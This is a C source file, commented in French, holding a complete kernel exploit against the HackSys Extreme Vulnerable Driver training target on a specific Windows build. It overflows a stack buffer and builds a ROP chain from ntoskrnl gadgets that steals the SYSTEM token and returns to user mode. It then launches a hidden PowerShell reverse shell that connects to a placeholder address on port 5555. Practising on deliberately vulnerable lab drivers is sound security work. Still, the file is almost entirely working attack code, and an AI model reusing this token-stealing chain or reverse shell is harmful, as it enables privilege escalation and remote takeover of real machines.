// HEVD Stack Buffer Overflow Non-GS semi dynamique 
// Simple Rerverse shell  : ROP chain → token stealing via PsActiveProcessHead 
//   + KTHREAD.ApcState.Process → retour user via swapgs; iretq ensuite listing 5555 tcp → acces shell system

#include <string.h>
#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <psapi.h>
#include <winternl.h>


#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")

#define IOCTL_stack_overs_flow_NON_Gs 0x222003
#define rop_OFFSET_rip 0x818 // offset saved rip
#define BUFF_taille    0xC00 // debordement 

// Gadgets (offsets depuis base ntoskrnl) par contre ce sont les gadgets adapter que aux context suivant :

// ProductName    DisplayVersion CurrentBuild  UBR
//___________________________________________________
//Windows 10~11 Pro 25H2           26200        8037

// a la moindre mise a jour = programme non fonctonelle donc il crashera 

#define OFFSET_POP_RCX           0x257e2a   // _____________________________________________pop rcx depile 8 octet
#define OFFSET_POP_RAX           0x20c2e0   // _____________________________________________pop rax depile 8 octet
#define OFFSET_MOV_RAX_RCX       0x46a5bc   // mov rax, [rcx]_______________________________Lecture 8 octets : rax → [rcx]
#define OFFSET_MOV_RAX_RAX       0x245736   // mov rax, [rax]_______________________________Lecture 8 octets : rax → [rax]
#define OFFSET_SUB_RAX_RCX       0x43303e   // sub rax, rcx_________________________________Soustraction : rax - rcx
#define OFFSET_ADD_RAX_0x10      0x70ceeb   // add rax, 0x10; ret___________________________addition : rax + 0x10
#define OFFSET_ADD_RAX_0x78      0xbb84e1   // add rax, 0x78; ret___________________________addition : rax + 0x78
#define OFFSET_ADD_RAX_0xb0      0x36fdb5   // add rax, 0xb0; ret___________________________addition : rax + 0xb0
#define OFFSET_MOV_RDX_RAX       0x208fb4   // mov rdx, rax; add rsp, 0x18; ret_____________copie : rax → rdx / decalage (24 octets) : RSP + 0x18
#define OFFSET_MOV_RDX_RAX_RET   0x43f5ed   // mov [rdx], rax; ret__________________________Ecriture 8 octets : rax → [rdx]
#define OFFSET_MOV_GS_RAX        0x41c4e0   // mov rax, gs:[0x188]; ret_____________________Lecture 8 octets : rax → KTHREAD courant
#define OFFSET_MOV_RCX_RAX       0x2b5716   // mov [rcx], rax; ret__________________________Écriture 8 octets : rax → [rcx]
#define OFFSET_MOV_DWORD_RDX_EAX 0x6a5e15   // add al, 9; mov [rdx], eax; ret_______________addition : al (1 octet) + 9 / Ecriture 4 octets : eax → [rdx]
#define OFFSET_SWAPGS_IRETQ      0x6aa813   // swapgs; iretq________________________________Retour Ring 3 (user normal)

// Offsets structures kernel dan Winbdg 

#define PsActiveProcessHead          0xF05980 // Adresse de la liste des processus actifs
#define OFFSET_ACTIVE_PROCESS_LINKS  0x1d8   // Décalage du lien de processus dans EPROCESS
#define OFFSET_EPROCESS_TOKEN        0x248   // Décalage du champ Token dans EPROCESS
#define OFFSET_KTHREAD_APC_PROCESS   0xb8    // Décalage du champ ApcState.Process dans KTHREAD
#define OFFSET_KTHREAD_APC_DISABLE   0x1e4   // Décalage du champ KernelApcDisable dans KTHREAD
#define OFFSET_KTHREAD_CURRENT       0x188   // Décalage du champ KTHREAD dans KPCR via GS

static char *buff_ptr = NULL;  


// spawnshell : point d'entrée en ring 3 après iretq

void spawnshell(void){
    printf("[V]coucou\n");
    system("whoami");  // prouver qu'on est autorite nt\syst?me                                                                    listing port tcp
    system("whoami /priv");
    system("powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('<ADDRESSE IPV4 DE LA VM',5555);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([Text.Encoding]::ASCII).GetBytes($r + 'PS ' + (pwd).Path + '> ');$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"");
    system("pause");
    ExitProcess(0);
}


// GetKernelBase : résout ntoskrnl.exe via EnumDeviceDrivers

UINT64 GetKernelBase(void) {
    LPVOID driver[1024];
    DWORD cbNeeded = 0;

    if (!EnumDeviceDrivers(driver, sizeof(driver), &cbNeeded))
        return 0;

    DWORD Max_drivers = sizeof(driver) / sizeof(driver[0]);
    DWORD count = cbNeeded / sizeof(LPVOID);
    if (count > Max_drivers)
        count = Max_drivers;

    for (DWORD i = 0; i < count; i++) {
        if (driver[i] == NULL)
            continue;
        char nom[MAX_PATH] = { 0 };
        if (GetDeviceDriverBaseNameA(driver[i], nom, sizeof(nom))) {
            if (_stricmp(nom, "ntoskrnl.exe") == 0 ||
                _stricmp(nom, "ntkrnlmp.exe") == 0 ||
                _stricmp(nom, "ntkrnlpa.exe") == 0 ||
                _stricmp(nom, "ntkrpamp.exe") == 0)
                return (UINT64)(driver[i]);
        }
    }
    return 0;
}


// add_rax : ajoute N copies de `gadget` à la ROP chain

void add_rax(UINT64 *la_rop, int *i, UINT64 gadget, int count){
    for (int q = 0; q < count; q++)
        la_rop[(*i)++] = gadget;
}

int main(void){
    setvbuf(stdout, NULL, _IONBF, 0);

    char buffer[BUFF_taille];
    buff_ptr = buffer;

    //  Détection build  API WINDOWS (info seulement il sert a rien dans l'exploit ) 
    DWORD dwMajor = 0, dwMinor = 0, dwBuild = 0, dwUbr = 0;
    typedef LONG(WINAPI* RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");

    if (hNtdll) {
        RtlGetVersionPtr RtlGetVersion =
            (RtlGetVersionPtr)GetProcAddress(hNtdll, "RtlGetVersion");
        if (RtlGetVersion) {
            RTL_OSVERSIONINFOW osvi = { sizeof(osvi) };
            if (RtlGetVersion(&osvi) == 0) {
                dwMajor = osvi.dwMajorVersion;
                dwMinor = osvi.dwMinorVersion;
                dwBuild = osvi.dwBuildNumber;
                DWORD dwTaille = sizeof(dwUbr);
                RegGetValueW(HKEY_LOCAL_MACHINE,
                    L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                    L"UBR", RRF_RT_REG_DWORD, NULL, &dwUbr, &dwTaille);
                printf("[V] Windows : %lu.%lu | Build : %lu.%lu\n",
                       dwMajor, dwMinor, dwBuild, dwUbr);
            }
        }
    }

    UINT64 base_nt = GetKernelBase(); // cherche dynamiquemment l'offset base_nt dans kernel base 
    if (!base_nt) { return 1; }
    printf("[V] base_nt = 0x%llx\n", base_nt);

    // Stack user pour le retour après iretq 
    // iretq attend RSP = 16n + 8 (ABI x64 à l'entrée d'une fonction)

    UINT64 utilisateur_stack = ((UINT64)buffer + 0x800) & ~0xF;
    utilisateur_stack += 8; // decalage 8 octets 

    //  Résolution dynamique des gadgets 
    UINT64 pop_rcx           = base_nt + OFFSET_POP_RCX;
    UINT64 pop_rax           = base_nt + OFFSET_POP_RAX;
    UINT64 mov_rax_rcx       = base_nt + OFFSET_MOV_RAX_RCX;
    UINT64 mov_rax_rax       = base_nt + OFFSET_MOV_RAX_RAX;
    UINT64 sub_rax_rcx       = base_nt + OFFSET_SUB_RAX_RCX;
    UINT64 add_rax_0x10      = base_nt + OFFSET_ADD_RAX_0x10;
    UINT64 add_rax_0x78      = base_nt + OFFSET_ADD_RAX_0x78;
    UINT64 add_rax_0xb0      = base_nt + OFFSET_ADD_RAX_0xb0;
    UINT64 mov_rdx_rax       = base_nt + OFFSET_MOV_RDX_RAX;
    UINT64 mov_rdx_rax_ret   = base_nt + OFFSET_MOV_RDX_RAX_RET;
    UINT64 mov_gs_rax        = base_nt + OFFSET_MOV_GS_RAX;
    UINT64 mov_rcx_rax       = base_nt + OFFSET_MOV_RCX_RAX;
    UINT64 ps_active_head    = base_nt + PsActiveProcessHead;
    UINT64 mov_dword_rdx_eax = base_nt + OFFSET_MOV_DWORD_RDX_EAX;
    UINT64 swapgs_iretq      = base_nt + OFFSET_SWAPGS_IRETQ;

    // Préparation du buffer 
    memset(buffer, 'A', rop_OFFSET_rip);
    unsigned long long *la_rop = (UINT64*)(buffer + rop_OFFSET_rip);
    int i = 0;

    //  la chain rop
    
    // etape 1 : lire le token system  → sauvegarder à buffer+0x880

    //   PsActiveProcessHead.Flink → &System.ActiveProcessLinks
    //   - 0x1d8 → &System.EPROCESS
    //   + 0x248 → &System.EPROCESS.Token
    //   [rax]   → Token system (valeur)
    //   [buffer+0x880] = Token system

    la_rop[i++] = pop_rcx; // chargement de rcx 
    la_rop[i++] = ps_active_head;  // lecture en tete processus 
    la_rop[i++] = mov_rax_rcx;          // rax = [ps_active_head] = Flink
    la_rop[i++] = pop_rcx; // recharge rcx 
    la_rop[i++] = OFFSET_ACTIVE_PROCESS_LINKS; // rcx lit 0x1d8
    la_rop[i++] = sub_rax_rcx;          //  -0x1d8 donc on recule vers rax = &System.EPROCESS
    add_rax(la_rop, &i, add_rax_0x10, 7);// +0x70
    add_rax(la_rop, &i, add_rax_0x78, 1);// +0x78
    add_rax(la_rop, &i, add_rax_0xb0, 2);// +0x160  → total +0x248 = Token
    la_rop[i++] = mov_rax_rax;          // rax = [rax] = Token SYSTEM
    la_rop[i++] = pop_rcx; // recharge rcx 
    la_rop[i++] = (UINT64)(buffer + 0x880); //rcx lit  [buffer+0x880] (on va le copier vers rax qui contient le token)
    la_rop[i++] = mov_rcx_rax;          // [buffer+0x880] = Token SYSTEM

  
    // etape 2 : trouver &my_EPROCESS.Token → rdx
 
    //   gs:[0x188] → KTHREAD
    //   + 0xB8 → &KTHREAD.ApcState.Process (pointer vers mon EPROCESS)
    //   + 0x248 → &my_EPROCESS.Token
    //   rdx = cette adresse

    la_rop[i++] = mov_gs_rax;
    add_rax(la_rop, &i, add_rax_0x78, 1); // +0x78
    add_rax(la_rop, &i, add_rax_0x10, 4); // +0x40  → total +0xB8
    la_rop[i++] = mov_rax_rax;          // rax = KTHREAD.ApcState.Process = &my_EPROCESS
    add_rax(la_rop, &i, add_rax_0x10, 7);// +0x70
    add_rax(la_rop, &i, add_rax_0x78, 1);// +0x78
    add_rax(la_rop, &i, add_rax_0xb0, 2);// +0x160  → total +0x248 = &my.Token
    la_rop[i++] = mov_rdx_rax;          // rdx = &my_EPROCESS.Token (+ add rsp,0x18)
    la_rop[i++] = 0x4141414141414141;   // junk 1 (add rsp,0x18)
    la_rop[i++] = 0x4141414141414141;   // junk 2
    la_rop[i++] = 0x4141414141414141;   // junk 3


    // STEP 3 : ecrire le token system dans mon token (le vol)
  

    la_rop[i++] = pop_rcx; // chargemnent rcx 
    la_rop[i++] = (UINT64)(buffer + 0x880); // rcx → [buffer+0x880]
    la_rop[i++] = mov_rax_rcx;          // rax = [buffer+0x880] = Token SYSTEM
    la_rop[i++] = mov_rdx_rax_ret;      // [rdx] = rax → my_EPROCESS.Token = Token SYSTEM


    // etape 4 : le apc_mistpatch (Win 11)

    //   gs:[0x188] → KTHREAD
    //   + 0x1E4 → &KTHREAD.CombinedApcDisable
    //   écrire 0 (4 octets) via "add al, 9" sur 0xF7 → AL = 0 → EAX = 0

    la_rop[i++] = mov_gs_rax;
    la_rop[i++] = pop_rcx;
    la_rop[i++] = 0xFFFFFFFFFFFFFE1C;   // -0x1E4
    la_rop[i++] = sub_rax_rcx;          // rax = KTHREAD + 0x1E4
    la_rop[i++] = mov_rdx_rax;          // rdx = &KTHREAD.CombinedApcDisable
    la_rop[i++] = 0x4141414141414141;   // junk 1
    la_rop[i++] = 0x4141414141414141;   // junk 2
    la_rop[i++] = 0x4141414141414141;   // junk 3
    la_rop[i++] = pop_rax;
    la_rop[i++] = 0xF7;
    la_rop[i++] = mov_dword_rdx_eax;    // add al,9 → EAX=0 ; [rdx]=0 = pas de crash


    // etape 5 : retour user via SWAPGS; IRETQ

    //   iretq frame : RIP, CS, RFLAGS, RSP, SS

    la_rop[i++] = swapgs_iretq;
    la_rop[i++] = (UINT64)spawnshell; // au moment du reverse shell
    la_rop[i++] = 0x33;                 // CS (user 64-bit)
    la_rop[i++] = 0x202;                // RFLAGS (IF=1)
    la_rop[i++] = utilisateur_stack;    // RSP user
    la_rop[i++] = 0x2b;                 // SS

  
    // ouverture du devis 
  

    HANDLE hDevice = CreateFileA(
        "\\\\.\\HackSysExtremeVulnerableDriver",
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[V] Impossible d'ouvrir le driver : %lu\n", GetLastError()); // echec propre pas silencieux 
        return 1;
    }

    // controle de ce  devis 

    DWORD bytesReturned = 0;
    DeviceIoControl(hDevice, IOCTL_stack_overs_flow_NON_Gs,
                    buffer, (DWORD)BUFF_taille,
                    NULL, 0, &bytesReturned, NULL);

    CloseHandle(hDevice);
    return 0;
}
